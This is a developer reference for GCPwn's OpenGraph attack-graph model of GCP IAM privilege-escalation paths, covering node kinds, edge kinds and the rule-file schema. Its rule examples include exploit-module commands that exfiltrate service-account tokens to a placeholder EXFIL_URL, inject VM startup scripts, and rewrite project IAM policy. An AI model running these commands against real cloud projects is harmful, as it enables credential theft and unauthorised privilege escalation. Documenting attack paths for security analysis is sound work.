# OpenGraph — Developer Reference

**Who this page is for:** contributors who want to understand or extend GCPwn's OpenGraph model and rule files. Every major concept, correct graph shape, field semantic, and authoring invariant is here. Read this before touching any OpenGraph code or rule files.

---

## Table of Contents

- [TL;DR — The 10 Things You Must Know](#user-content-tldr--the-10-things-you-must-know)
- [Graph Model](#user-content-graph-model)
- [Node Kinds](#user-content-node-kinds)
- [Edge Kinds (Non-Rule)](#user-content-edge-kinds-non-rule)
- [Rule File Architecture](#user-content-rule-file-architecture)
- [Single-Permission Rules](#user-content-single-permission-rules)
- [Combo Rules — Two Variants](#user-content-combo-rules--two-variants)
- [Combo Rules — via=capability (CREATE Paths)](#user-content-combo-rules--viacapability-create-paths)
- [GCPIamCapability Node Identity](#user-content-gcpiamcapability-node-identity)
- [Combo Rules — via=resource (UPDATE/Existing Paths)](#user-content-combo-rules--viaresource-updateexisting-paths)
- [Stage 4: RunsAs Edges](#user-content-stage-4-runsas-edges--what-they-are-and-are-not)
- [Combo Rule Inventory](#user-content-combo-rule-inventory)
- [include_all_only Gating](#user-content-include_all_only-gating)
- [Inheritance and Ancestor Fan-Out](#user-content-inheritance-and-ancestor-fan-out)
- [Collapsed Role Edges](#user-content-collapsed-role-edges)
- [actAs Fan-Out: SA-Level vs Project-Level Bindings](#user-content-actas-fan-out-sa-level-vs-project-level-bindings)
- [setIamPolicy Target Resolution](#user-content-setiampolicy-target-resolution)
- [Adding a New PE Rule — Checklist](#user-content-adding-a-new-pe-rule--checklist)
- [Common Mistakes](#user-content-common-mistakes)

---

## TL;DR — The 10 Things You Must Know

1. **IAM bindings are nodes, not edges.** Every attack path goes `principal → binding-node → target`, never directly `principal → target`.
2. **Single-perm rules:** `principal -[HAS_IAM_BINDING]→ GCPIamSimpleBinding -[RULE_NAME]→ target`. No intermediate capability. No actAs. Straight to the target.
3. **Combo rules (via=capability):** `principal -[HAS_COMBO_BINDING]→ GCPIamMultiBinding -[RULE_NAME]→ GCPIamCapability -[RULE_NAME]→ target SA`. Use when the attacker CREATEs a resource that does not exist yet.
4. **Combo rules (via=resource):** `principal -[HAS_COMBO_BINDING]→ GCPIamMultiBinding -[RULE_NAME]→ real-resource-node -[RULE_NAME]→ target SA`. Use when the attacker UPDATEs an existing enumerated resource.
5. **`via` is NOT combo-only.** `via` is primarily a combo field, but single-perm rules may also carry it to steer the edge onto a real enumerated resource (`via: "resource"`) or a synthetic capability node (`via: "capability"`) instead of landing on the scope. 14 single-perm rules carry `via` today (GKE node-SA theft, Fleet gateway/cluster, Composer, Cloud SQL SSL, Developer Connect, Workstations, `UPDATE_CUSTOM_ROLE_ADD_PERMISSIONS`, `EXCHANGE_KSA_TOKEN_VIA_WIF`, …). It is parsed and honored, not ignored.
6. **The edge kind for every hop is the rule name (SCREAMING_SNAKE_CASE).** Rules have no `edge_type` field. The `edge` field in a combo rule sets the hop edge kind and equals the rule name by convention. The terminal edge (intermediate → target SA) also equals the rule name.
7. **`RunsAs` edges (Compute/Cloud Run/Cloud Function → SA) are independent topology edges.** They are NOT traversed during combo path resolution. Combo rules reach the SA via the `act_as` group match, not via `RunsAs`.
8. **`GCPIamCapability` is an intermediate hop node, not a binding node.** It appears only inside combo chains (via=capability). The two binding node kinds are `GCPIamSimpleBinding` (single-perm) and `GCPIamMultiBinding` (combo).
9. **setIamPolicy rules target the SCOPE NODE, not service accounts.** `CAN_MODIFY_PROJECT_IAM` → `GCPProject` node. `CAN_MODIFY_FOLDER_IAM` → `GCPFolder` node. `CAN_MODIFY_ORG_IAM` → `GCPOrganization` node.
10. **The rule file is `gcpwn/mappings/og_defined_edges.json` (schema version 5), organized by category keys.** Top-level keys: `_schema`, `priv_escalation`, `sensitive_resource_access`, `storage_read_access`, `collapsed_role_edges`. Inside a category, rules are grouped one level deeper by target service (`category → subcategory → RULE_NAME`); the loader flattens this and also accepts a flat `category → RULE_NAME` layout. There is no `"rules"` key. A rule is single-perm if it has `permissions` but no `requires`. It is combo if it has `requires` + `act_as`.

---

## Graph Model

GCPwn builds a BloodHound-compatible attack graph from GCP IAM data. Every node is a concrete or synthetic GCP entity. Edges are directional relationships.

### Core Design Principle

**IAM bindings are nodes.** Never draw an edge directly from a principal to a resource. The binding node carries scope, role, conditions, and permission evidence. Multiple principals reaching the same resource through different binding nodes is valid and expected.

### Graph Stages

| Stage | File | Purpose |
| --- | --- | --- |
| Stage 1 | `stage_1_principals.py` | Seed identity nodes (users, groups, SAs) and membership edges |
| Stage 2 | `stage_2_policy_bindings.py` + helpers | IAM policy bindings → binding nodes and dangerous-rule edges |
| Stage 3 | `stage_3_inferred_permissions.py` | Inferred/implied permissions (replays dangerous rules over implied grants) |
| Stage 4 | `stage_4_resource_expansion.py` | Resource topology, `ExistsInProject`, `RunsAs`, WIF pool/provider edges (incl. `CanFederateWith` / `CanFederateAs` and `wif_exposure` badges) |
| Stage 5 | `stage_5_allowlist_trim.py` | Prune low-signal islands (skipped when `--include-all`) |
| Stage 6 | `stage_6_deny_policies.py` | Apply IAM Deny policies — drop / flag (`deny_policy_in_play=True`) / repoint affected edges (opt-in via `--deny-policies`) |

---

## Node Kinds

### Identity / Principal Nodes

| Node Kind | Principal token | Notes |
| --- | --- | --- |
| `GoogleUser` | `user:<email>` | From Workspace enumeration or IAM binding data |
| `GoogleGroup` | `group:<email>` | From Workspace enumeration or IAM binding data |
| `GoogleWorkspaceTenant` | `workspace_tenant:<customer>` | Hub node for domain-wide delegation (DWD) connections |
| `PrincipalsInOrg` | `principals_in_org:<customer>` | Any authenticated Workspace user in the tenant |
| `GCPServiceAccount` | `serviceAccount:<email>` | IAM SA; also the target node for combo rules |
| `GCPDomainPrincipal` | `domain:<domain>` | Domain principal |
| `GCPAllUsers` | `allUsers` | Public/unauthenticated access |
| `GCPAllAuthenticatedUsers` | `allAuthenticatedUsers` | Any Google-authenticated user |
| `GCPPrincipalSet` | `principalSet://...` | WIF group/attribute/wildcard, CRM SA sets |
| `GCPPrincipal` | `principal://...` (fallback) | Upgraded to specific kind when prefix is learned |
| `GCPExternalIdentitySource` | synthetic (per WIF provider) | The external IdP/attribute condition a WIF provider trusts; source of `CanFederateWith` / `CanFederateAs` edges |

### IAM Structure Nodes

| Node Kind | When used |
| --- | --- |
| `GCPIamSimpleBinding` | **Binding node for single-perm rules and simple multi-perm rules.** One grant satisfies the path. |
| `GCPIamMultiBinding` | **Binding node for combo rules.** Two or more distinct grants combine to satisfy the rule. |
| `GCPIamCapability` | **Intermediate hop node for `via=capability` combo rules only.** Represents the potential to CREATE a resource. NOT a binding node. |

### Resource Nodes

`GCPProject`, `GCPFolder`, `GCPOrganization`, `GCPComputeInstance`, `GCPCloudFunction`, `GCPCloudRunService`, `GCPCloudRunJob`, `GCPBucket`, `GCPSecret`, `GCPServiceAccountKey`, `GCPWorkloadIdentityPool`, `GCPWorkloadIdentityProvider`, and many others. Full list in [OpenGraph - Node/Edge Tables](OpenGraph-Node-Edge-Tables).

---

## Edge Kinds (Non-Rule)

These structural edge kinds are emitted by the pipeline stages. They use camelCase (not rule-name SCREAMING_SNAKE_CASE).

| Edge Kind | Meaning |
| --- | --- |
| `HAS_IAM_BINDING` | Principal contributes to a `GCPIamSimpleBinding` node |
| `HAS_COMBO_BINDING` | Principal contributes to a `GCPIamMultiBinding` node |
| `HasImpliedPermissions` | Principal contributes to an inferred-permission binding node (stage 3) |
| `POLICY_BINDINGS` | Binding node to target for non-dangerous bindings (`--include-all` mode) |
| `ROLE_OWNER` | Collapsed edge for `roles/owner` grants (replaces many individual dangerous-rule edges) |
| `ROLE_EDITOR` | Collapsed edge for `roles/editor` grants |
| `RunsAs` | Topology edge: Compute instance / Cloud Run service / Cloud Run job / Cloud Function → attached SA. Emitted in stage 4. **Not traversed during combo path resolution.** |
| `ExistsInProject` | Resource node → project (structural topology) |
| `ServiceAccountKeyFor` | SA key → SA |
| `MemberOfPrincipalSet` | SA → CRM principal set membership node |
| `IdentityProviderInPool` | WIF provider → pool |
| `FederatedPrincipalInPool` | WIF principal/principal-set → pool |
| `CanFederateWith` | `GCPExternalIdentitySource` → WIF provider the provider trusts (a broad/unconditioned external identity source) |
| `CanFederateAs` | `GCPExternalIdentitySource` → pool-wide `GCPPrincipalSet` the federated identity lands on |
| `MemberOf` | Principal → Google Group |
| `InDomain` | Principal → `GCPDomainPrincipal` node by email suffix |
| `CanImpersonate` | Workspace super-admin → every Workspace user |
| `CanResetPassword` | Workspace super-admin → every Workspace user |
| `DomainWideDelegateTo` | DWD SA → every Workspace user in the tenant |
| `DelegatesInto` | DWD SA → `GoogleWorkspaceTenant` hub |
| `WorkspaceMember` | Workspace user → `GoogleWorkspaceTenant` hub |
| `CanJoin` | Public/org-domain → self-join-open group |
| `CanRead` | `GCPAllUsers` → public Drive file |

The identity/membership edge **definitions** (super-admin `CanImpersonate` / `CanResetPassword`, DWD, `MemberOf`, `CanJoin`, `CanRead`) are canonical in [OpenGraph - Node/Edge Tables > Identity / Membership Edges](OpenGraph-Node-Edge-Tables#user-content-identity--membership-edges); the `MemberOfPrincipalSet` CRM service-account principal sets are canonical in [Cloud Resource Manager ServiceAccount Principal Sets](OpenGraph-Node-Edge-Tables#user-content-cloud-resource-manager-serviceaccount-principal-sets).

### WIF Exposure Badge

Stage 4 tags each `GCPWorkloadIdentityProvider` / `GCPExternalIdentitySource` with blue-team-readable `wif_exposure_tier` / `wif_exposure_source` / `wif_exposure` properties so an analyst can see at a glance how open a federation path is (`external_unscoped` widest → `external_pinned` narrowest). `allUsers` is the only principal ever described as "anonymous"; broad-but-authenticated WIF trust is `external_unscoped`, not anonymous. The full badge table and the WIF pool/provider/selector graph shapes are canonical in [OpenGraph - Node/Edge Tables > Workload Identity Pools and Providers](OpenGraph-Node-Edge-Tables#user-content-workload-identity-pools-and-providers).

---

## Rule File Architecture

**File:** `gcpwn/mappings/og_defined_edges.json`

**Schema version:** 5. (v5 added the `default_include` single-perm flag and the `sa_token_theft_without_actas` setIamPolicy flag; see the field references below.)

**Top-level keys** (`category → subcategory → RULE_NAME`):

```json
{
  "_schema": { ... },
  "priv_escalation": {
    "iam": { "CAN_IMPERSONATE_SA": { ... }, ... },
    "compute": { "RESET_COMPUTE_STARTUP_SA": { ... }, ... }
  },
  "sensitive_resource_access": {
    "secretmanager": { "CAN_READ_SECRET_DATA": { ... } },
    "cloudkms": { ... }
  },
  "storage_read_access": { "CAN_READ_STORAGE_OBJECT": { ... } },
  "collapsed_role_edges": { ... }
}
```

Rules are organized by category, each grouped one level deeper by target service — not by a flat `"rules"` dict. (`storage_read_access` currently holds its one rule flat; the loader accepts either layout.) The loader splits single-perm from combo rules by checking for the `requires` key:
- No `requires` → single-permission rule
- Has `requires` → combo rule

Default category loaded: `priv_escalation` **only**. `sensitive_resource_access` is opt-in via `--edge-categories` — **except** `CAN_READ_SECRET_DATA`, which is flagged `default_include: true` and rides along in the default edge set (the one resource-access edge on by default). The rest of `sensitive_resource_access` and all of `storage_read_access` require `--edge-categories sensitive_resource_access` / `storage_read_access` (or `--edge-categories all`). For the full default-set rationale see [Default Behavior](OpenGraph-Default-Priv-Escalation-Mode#user-content-default-behavior); for the opt-in category tiers see [Edge Categories](OpenGraph-Overview-and-Usage#user-content-edge-categories).

---

## Single-Permission Rules

### What They Are

A single-perm rule fires when one binding grants one IAM permission. No multi-role combination needed.

### JSON Field Reference

| Field | Required | Description |
| --- | --- | --- |
| `permissions` | Yes | List of one permission (or `permission` singular, accepted) |
| `on` | Recommended | Resource type the permission scopes against (e.g. `"service-account"`, `"computeinstance"`). setIamPolicy rules also carry it, set to the scope type itself (`"project"` / `"folder"` / `"org"` / `"service-account"`); the edge then lands on that scope node. |
| `description` | Recommended | Human-readable description, preserved in edge properties |
| `example_command` | Recommended | GCPwn exploit command |
| `include_all_only` | Optional | Set `true` to suppress unless `--include-all` is passed |
| `require_node_sa` | Optional | Single-perm only. `true` fires the edge only against `k8scluster` resources that have a node pool with a non-default SA (`config_service_account`). Suppresses meaningless paths to clusters running as the Compute Engine default SA. |
| `via` | Optional | Steers the edge onto a real enumerated resource (`"resource"`) or a synthetic capability node (`"capability"`) instead of the scope node. 14 single-perm rules use it (see TL;DR #5). Honored by the parser, not combo-only. |
| `default_include` | Optional | `true` loads this rule in the DEFAULT edge set even when its category isn't selected. Only `CAN_READ_SECRET_DATA` uses it today. |
| `sa_token_theft_without_actas` | Optional (setIamPolicy rules) | `true`/`false`/`"partial"`. `false` or `"partial"` marks a resource-only setIamPolicy edge that is hidden by default and shown only with `--include-resource-iam`. |

**NOT in single-perm rules:** `requires`, `act_as`, `edge`. These are combo-only. (`via` is allowed on single-perm rules — see above.)

### Resource-only setIamPolicy rules (`--include-resource-iam`)

Six `CAN_MODIFY_*_IAM` rules are flagged `sa_token_theft_without_actas: false` (or `"partial"`) because setting IAM on that resource does not by itself steal the attached SA's token — reaching the SA still needs `actAs` (captured elsewhere). These rows are **hidden by default** and shown only with `--include-resource-iam`:

- `CAN_MODIFY_BUCKET_IAM`
- `CAN_MODIFY_COMPUTE_INSTANCE_IAM`
- `CAN_MODIFY_KMS_CRYPTOKEY_IAM`
- `CAN_MODIFY_CLOUD_RUN_SERVICE_IAM`
- `CAN_MODIFY_CLOUD_RUN_JOB_IAM` (`"partial"`)
- `CAN_MODIFY_CLOUD_RUN_FUNCTION_IAM`

Kept in the default graph (`sa_token_theft_without_actas: true`): the org/folder/project/SA setIamPolicy rules (`CAN_MODIFY_ORG_IAM`, `CAN_MODIFY_FOLDER_IAM`, `CAN_MODIFY_PROJECT_IAM`, `CAN_MODIFY_SA_IAM`) and `CAN_MODIFY_SECRET_MANAGER_SECRET_IAM`. For which scope node each setIamPolicy edge lands on, see [setIamPolicy Target Resolution](#user-content-setiampolicy-target-resolution).

**There is no `edge_type` field in any single-perm rule.** The emitted edge kind equals the rule name.

### Graph Shape

```
user:alice@example.com
  -[HAS_IAM_BINDING]->
GCPIamSimpleBinding: roles/iam.serviceAccountTokenCreator@service-account:sa@example-project.iam.gserviceaccount.com
  -[CAN_CREATE_SA_ACCESS_TOKEN]->
GCPServiceAccount: sa@example-project.iam.gserviceaccount.com
```

### Correct Example (CAN_CREATE_SA_ACCESS_TOKEN)

```json
"CAN_CREATE_SA_ACCESS_TOKEN": {
  "permissions": ["iam.serviceAccounts.getAccessToken"],
  "on": "service-account",
  "description": "Generate an OAuth2 access token for the target SA via the IAM Credentials API.",
  "example_command": "modules run exploit_generate_access_token --target-sa {target_sa} --project-id {project_id}"
}
```

### setIamPolicy Example (CAN_MODIFY_PROJECT_IAM)

`on: "project"` names the scope type, so the edge lands on the matching scope node: `CAN_MODIFY_PROJECT_IAM` → `GCPProject`, `CAN_MODIFY_FOLDER_IAM` (`on: "folder"`) → `GCPFolder`, `CAN_MODIFY_ORG_IAM` (`on: "org"`) → `GCPOrganization`. See [setIamPolicy Target Resolution](#user-content-setiampolicy-target-resolution) for the full target-node table.

<details>
<summary>Example JSON</summary>

```json
"CAN_MODIFY_PROJECT_IAM": {
  "permissions": ["resourcemanager.projects.setIamPolicy"],
  "on": "project",
  "description": "Set the IAM policy on a project, enabling arbitrary role grants.",
  "example_command": "gcloud projects set-iam-policy {project_id} policy.json"
}
```

</details>

### Single-Permission Rule Inventory

The rule set changes often, so this page does not hand-maintain the full list — it would go stale. Current counts (schema v5):

| Category | Single-perm rules | Loaded by default? |
| --- | --- | --- |
| `priv_escalation` | 32 | Yes |
| `sensitive_resource_access` | 11 | No — opt-in via `--edge-categories sensitive_resource_access` (or `all`), **except** `CAN_READ_SECRET_DATA`, which is `default_include` and loads by default |
| `storage_read_access` | 1 (`CAN_READ_STORAGE_OBJECT`, `on: bucket`) | No — needs `--edge-categories storage_read_access` or `all` |

> **Note:** the "32 single-permission rules / 52 combo rules" line printed at run time is rules **EVALUATED**, not edge kinds **graphed**. The 6 resource-only setIamPolicy rules are matched (so owner/editor fan-out works) and then trimmed from the default graph unless `--include-resource-iam` is passed.

Representative `priv_escalation` single-perm rules: `CAN_IMPERSONATE_SA`, `CAN_CREATE_SA_ACCESS_TOKEN`, `CAN_CREATE_SA_KEY`, `CAN_CREATE_SA_OIDC_TOKEN` (*`--include-all` only*), the `CAN_MODIFY_*_IAM` setIamPolicy family (project/folder/org/SA/compute-instance/cloud-run-function/cloud-run-service/cloud-run-job/secret/bucket/kms-cryptokey), `UPDATE_CUSTOM_ROLE_ADD_PERMISSIONS`, the `CAN_CREATE_/CAN_UPDATE_ACCESS_POLICY_BINDING_*` families, `EXCHANGE_KSA_TOKEN_VIA_WIF`, and the GKE node-SA theft rules (`ATTACH_GKE_POD_STEAL_NODE_SA`, `CREATE_GKE_POD_STEAL_NODE_SA`, `IMPERSONATE_SYSTEM_MASTERS_GROUP`, each `require_node_sa`). `sensitive_resource_access` covers data-read paths across BigQuery, Cloud KMS, Cloud SQL, Developer Connect, Workstations, Secret Manager and API Keys (e.g. `CAN_READ_SECRET_DATA`, `on: secrets`).

> **Note:** `CAN_SIGN_JWT_AS_SA` / `CAN_SIGN_BLOB_AS_SA` and the old `CAN_CREATE_SA_HMAC_KEY` / `CAN_CREATE_CLOUDBUILD_DEFAULT_IDENTITY` single-perm rules are **no longer in the rule set** — do not re-add them from memory.

The complete per-category inventory (every edge kind, permission, and target) is canonical in [OpenGraph - Node/Edge Tables > Dangerous Rule Edges](OpenGraph-Node-Edge-Tables#user-content-dangerous-rule-edges).

<details id="print-current-rule-set">
<summary>Print the current rule set (single-perm + combo) from <code>og_defined_edges.json</code></summary>

```bash
python3 - <<'PY'
import json
d = json.load(open('gcpwn/mappings/og_defined_edges.json'))
def walk(node, singles, combos):
    for name, r in node.items():
        if not isinstance(r, dict):
            continue
        if r.get('requires'):
            combos.setdefault(r.get('via', '?'), []).append(name)
        elif 'permissions' in r:
            singles.append((name, r.get('permissions'), 'include_all_only' if r.get('include_all_only') else ''))
        else:
            walk(r, singles, combos)  # subcategory
for cat in ('priv_escalation', 'sensitive_resource_access', 'storage_read_access'):
    singles, combos = [], {}
    walk(d.get(cat, {}), singles, combos)
    print(f'== {cat}: single-perm ==')
    for n, p, flag in singles:
        print(' ', n, p, flag)
    for via, names in combos.items():
        print(f'== {cat}: combo via={via} ({len(names)}) ==')
        for n in sorted(names):
            print('  ', n)
PY
```

</details>

---

## Combo Rules — Two Variants

Combo rules require permissions from multiple distinct IAM bindings. The attacker needs `actAs` on a target SA PLUS some resource-level capability.

### Key: Both Hops Use the Rule Name

In `og_defined_edges.json` schema v5, combo rules have an `edge` field set to the rule name, and no `edge_type` field. The parser falls back to the rule name for the terminal edge when `edge_type` is absent. Result: **both the hop edge and the terminal edge emit the rule name as the edge kind.**

```
GCPIamMultiBinding -[RULE_NAME]-> GCPIamCapability -[RULE_NAME]-> target SA
```

### Compact JSON Form (What You Write)

```json
"RULE_NAME": {
  "requires": [
    { "permissions": [...], "on": "<resource_token>", "status_in": [...] }
  ],
  "act_as": { "permissions": ["iam.serviceAccounts.actAs"], "on": "service-account" },
  "edge": "RULE_NAME",
  "via": "capability | resource",
  "same_project_required": true,
  "description": "...",
  "example_command": "..."
}
```

### Combo Field Reference

| Field | Required | Description |
| --- | --- | --- |
| `requires` | Yes | List of permission-group objects. Each group specifies `permissions`, optional `on` (resource type the permissions scoped against), optional `status_in` (filter by resource status, e.g. `["RUNNING"]`) |
| `act_as` | Yes | The `actAs` permission group. Always `{ "permissions": ["iam.serviceAccounts.actAs"], "on": "service-account" }` |
| `edge` | Yes | The edge kind emitted from `GCPIamMultiBinding` to the **intermediate** hop node (capability or resource). Set to the rule name by convention. |
| `via` | Yes | `"capability"` if the intermediate node is synthetic (CREATE path). `"resource"` if the intermediate node is an existing enumerated resource (UPDATE/existing path). |
| `requires_resource_exists` | Optional | In the v5 `combo_fields` list. `true` requires a matching enumerated resource to exist in the DB before the edge fires (used by `via=capability` rules that still need a real precondition resource). |
| `capability_resource_type` | Optional | In the v5 `combo_fields` list. Resource type the synthetic capability node is keyed against. |
| `same_project_required` | Optional | Default `true`. Set `false` to allow cross-project SA targets (must also pass `--cross-sa-project-allowed`). Code-supported, but **not** in the documented v5 `combo_fields` list in `_schema`. |
| `status_in` | Optional (per `requires` element) | Filter the intermediate resource by status (e.g. `["RUNNING"]`). Listed in v5 `combo_fields` as a `requires` element sub-key. |
| `description` | Recommended | Human-readable description |
| `example_command` | Recommended | GCPwn exploit command |

**There is no `edge_type` field in any current combo rule.** The terminal edge from the intermediate node to the target SA defaults to the rule name when `edge_type` is absent.

---

## Combo Rules — via=capability (CREATE Paths)

Use `via=capability` when the attack requires **creating a new resource** that does not yet exist. The intermediate `GCPIamCapability` node represents the *potential* to perform that creation.

### Graph Shape

```
attacker
  -[HAS_COMBO_BINDING]->
GCPIamMultiBinding: CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA@project:example-project
  -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]->
GCPIamCapability: CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA@project:example-project
  -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]->
GCPServiceAccount: target-sa@example-project.iam.gserviceaccount.com
```

### Correct Example (CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA)

```json
"CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA": {
  "requires": [
    {
      "permissions": ["cloudfunctions.functions.create"],
      "on": "cloudfunction"
    },
    {
      "permissions": ["cloudfunctions.functions.call"],
      "on": "cloudfunction"
    }
  ],
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "edge": "CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA",
  "via": "capability",
  "same_project_required": true,
  "description": "Deploy a new Cloud Function bound to the target SA and invoke it to exfiltrate the SA's OAuth token.",
  "example_command": "modules run exploit_cloudfunctions_function_as_sa --project-id {project_id} --target-sa {target_sa} --create --exfil-url https://EXFIL_URL"
}
```

Note: the `requires` list has TWO groups (create, then call). Multiple groups combine — all must be satisfied.

---

## GCPIamCapability Node Identity

Each `GCPIamCapability` node is keyed on `(rule_name, scope_token, hop_id, contributing_binding_id)`. This makes every combo binding's capability node **unique to that binding**. A principal's capability node leads only to the SAs reachable by that principal's own `actAs` scope — no cross-principal target accumulation.

**Concretely:** if principal A has `cloudfunctions.admin + actAs on SA-X` and principal B has similar permissions on SA-Y, they each get their own `GCPIamCapability` node:

```
# Principal A
A -[HAS_COMBO_BINDING]-> combo_A -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> cap_A -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> SA-X

# Principal B
B -[HAS_COMBO_BINDING]-> combo_B -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> cap_B -[CREATE_AND_INVOKE_CLOUDFUNCTION_AS_SA]-> SA-Y
```

There is no shared capability node. A's path does not extend to SA-Y. B's path does not extend to SA-X.

**Exception — project-level actAs:** If a principal has `iam.serviceAccounts.actAs` at project scope (e.g. `roles/iam.serviceAccountUser` granted at the project), their one binding covers all SAs in the project. That principal's capability node will have terminal edges to every enumerated SA in the project — this is correct, because they genuinely can target any of them.

### Contrast with via=resource

For `via=resource` rules, the intermediate node is a **real enumerated resource** (a specific Compute instance or Cloud Tasks queue). That node **is** shared across multiple combo bindings — any principal who can affect that resource appears in its attack graph, which is intentional. The SA target comes from `act_as` group matching (same as capability rules), but the intermediate resource is fixed: it is the same physical object regardless of which principal exploits it.

```
# Both principals can target the same compute instance
combo_A -[RESET_COMPUTE_STARTUP_SA]-> computeinstance:vm-X (shared node)
combo_B -[RESET_COMPUTE_STARTUP_SA]-> computeinstance:vm-X (same node)
```

| Intermediate node type | Shared across principals? | Why |
| --- | --- | --- |
| `GCPIamCapability` (via=capability) | No — unique per combo binding | Attacker chooses which SA to bind at create time; cross-principal sharing would produce false paths |
| Real resource node (via=resource) | Yes — resource is the same object | Multiple attackers can exploit the same existing resource; each reaches the SA they have actAs on |

---

## Combo Rules — via=resource (UPDATE/Existing Paths)

Use `via=resource` when the attack targets an **already-existing enumerated resource** (Compute instance, Cloud Tasks queue, etc.). The intermediate node is a real resource discovered during scanning.

### Graph Shape

```
attacker
  -[HAS_COMBO_BINDING]->
GCPIamMultiBinding: RESET_COMPUTE_STARTUP_SA@project:example-project
  -[RESET_COMPUTE_STARTUP_SA]->
GCPComputeInstance: projects/example-project/zones/us-central1-a/instances/vm-1
  -[RESET_COMPUTE_STARTUP_SA]->
GCPServiceAccount: worker-sa@example-project.iam.gserviceaccount.com
```

The terminal edge source is the **real resource node**, not the `GCPIamMultiBinding`. The target SA comes from the `act_as` group matching.

### Correct Example (RESET_COMPUTE_STARTUP_SA)

```json
"RESET_COMPUTE_STARTUP_SA": {
  "requires": [
    {
      "permissions": [
        "compute.instances.get",
        "compute.instances.setMetadata",
        "compute.instances.reset"
      ],
      "on": "computeinstance",
      "status_in": ["RUNNING"]
    }
  ],
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "edge": "RESET_COMPUTE_STARTUP_SA",
  "via": "resource",
  "description": "Inject a startup script into a RUNNING Compute Engine instance and reset it to execute code as the instance's attached service account.",
  "example_command": "modules run exploit_compute_instance_as_sa --method reset_meta --instance-name {target_resource} --zone {zone} --exfil-url https://EXFIL_URL"
}
```

### Critical: the `on` Field Is Mandatory for via=resource

The `requires` group **MUST include `on: "<resource_token>"`**. Without it, the `hop_selector` is empty and the intermediate node resolves to the project scope instead of the actual resource. The rule fires but points at the wrong node.

Supported `on` tokens for current `via=resource` rules:
- `computeinstance` — two rules (`RESET_COMPUTE_STARTUP_SA` / `START_COMPUTE_STARTUP_SA`); stage 4 emits `RunsAs` edges for compute
- `cloudrunjob` / `cloudrunworkerpool` / `cloudrunservice` — the `SSH_CLOUDRUN_*_AS_SA` rules; stage 4 emits `RunsAs` edges for Cloud Run
- `cloudtasksqueue` — one rule (`CREATE_CLOUDTASKS_TASK_ON_EXISTING_QUEUE_AS_SA`); the SA target comes from the `act_as` group match, not `RunsAs`

If adding a `via=resource` rule whose intermediate resource carries an SA identity (e.g. a VM that runs as an SA), also add `RunsAs` edge emission in `stage_4_resource_expansion.py` so the topology edge appears in the graph. Resources whose SA target is determined purely by the attacker's `actAs` permission (like Cloud Tasks queue + HTTP task) do not require `RunsAs` edges.

---

## Stage 4: RunsAs Edges — What They Are and Are Not

Stage 4 (`stage_4_resource_expansion.py`) emits structural topology edges:

```
GCPComputeInstance  -[RunsAs]-> GCPServiceAccount
GCPCloudRunService  -[RunsAs]-> GCPServiceAccount
GCPCloudRunJob      -[RunsAs]-> GCPServiceAccount
GCPCloudFunction    -[RunsAs]-> GCPServiceAccount
```

**What RunsAs edges ARE:** BloodHound graph topology showing which SA a runtime resource executes as. Useful for manual attack-path tracing and for understanding what SAs are reachable via runtime compromise.

**What RunsAs edges ARE NOT:** `RunsAs` edges are NOT traversed during combo rule resolution in stage 2. The terminal edge in a `via=resource` combo path connects to the SA from the **`act_as` group match** (SAs the attacker has `iam.serviceAccounts.actAs` on), not by following `RunsAs` edges.

The relationship between the two:
- The `requires` group selects the intermediate resource (e.g. a RUNNING compute instance)
- The `act_as` group selects the target SA (e.g. a SA the attacker has actAs on)
- In practice: to RESET a VM that runs as SA `X`, GCP requires `actAs` on SA `X`. So the attacker's `actAs` permission and the VM's `RunsAs` SA are the same entity — but they are matched independently through their respective permission groups, not by traversal.

---

## Combo Rule Inventory

`priv_escalation` holds **46 `via=capability`** combo rules (CREATE-a-new-resource paths) and **6 `via=resource`** combo rules (use-an-existing-resource paths). The capability set is large and grows most releases (Cloud Function/Run/Build, Scheduler, Tasks, Workflows, Batch, Dataproc, Dataflow, Dataplex, Vertex AI, App Engine, Composer, Workbench/Notebooks, TPU, Workstations, Data Fusion, Cloud Deploy, Deployment/Infra Manager, VM Migration, API Gateway, Firebase, WIF impersonation, …), so it is not hand-listed here. The full combo-rule inventory grouped by service is canonical in [OpenGraph - Node/Edge Tables > Dangerous Rule Edges](OpenGraph-Node-Edge-Tables#user-content-default-multi-permission-rule-edges-combo-targets); print the current set from your own rule file with the [rule-set snippet](#user-content-single-permission-rule-inventory) under Single-Permission Rule Inventory.

### via=resource (UPDATE / existing-resource paths) — 6 rules

The intermediate node is a real enumerated resource; every `requires` group carries `on` (see below).

| Edge Kind (= Rule Name) | Intermediate Resource | Notes |
| --- | --- | --- |
| `RESET_COMPUTE_STARTUP_SA` | `computeinstance` (`status_in: RUNNING`) | Inject startup script + reset RUNNING VM |
| `START_COMPUTE_STARTUP_SA` | `computeinstance` (`status_in: STOPPED`) | Inject startup script + start STOPPED VM |
| `SSH_CLOUDRUN_JOB_AS_SA` | `cloudrunjob` | SSH into an existing Cloud Run job executing as target SA |
| `SSH_CLOUDRUN_WORKERPOOL_AS_SA` | `cloudrunworkerpool` | SSH into an existing Cloud Run worker pool as target SA |
| `SSH_CLOUDRUN_SERVICE_AS_SA` | `cloudrunservice` (+ `project`-scope group) | SSH into an existing Cloud Run service as target SA |
| `CREATE_CLOUDTASKS_TASK_ON_EXISTING_QUEUE_AS_SA` | `cloudtasksqueue` | Enqueue a task on an existing queue that runs as target SA |

> **Note:** the old `IAP_TUNNEL_TO_VM_SA` rule is **no longer in the rule set** — do not re-add it from memory.

---

## include_all_only Gating

Rules with `"include_all_only": true` are suppressed in default output. They only fire when the user passes `--include-all`.

**Use `include_all_only: true` for:**
- Credentials that are scoped too narrowly to be a full GCP API token (OIDC tokens are audience-scoped)
- Escalation paths requiring uncommon conditions
- High-noise low-signal rules

**Default rules (no gating):** Rules that produce a full GCP OAuth2 access token, including `getAccessToken`, Cloud Function/Cloud Run invocation, and all CREATE-resource paths.

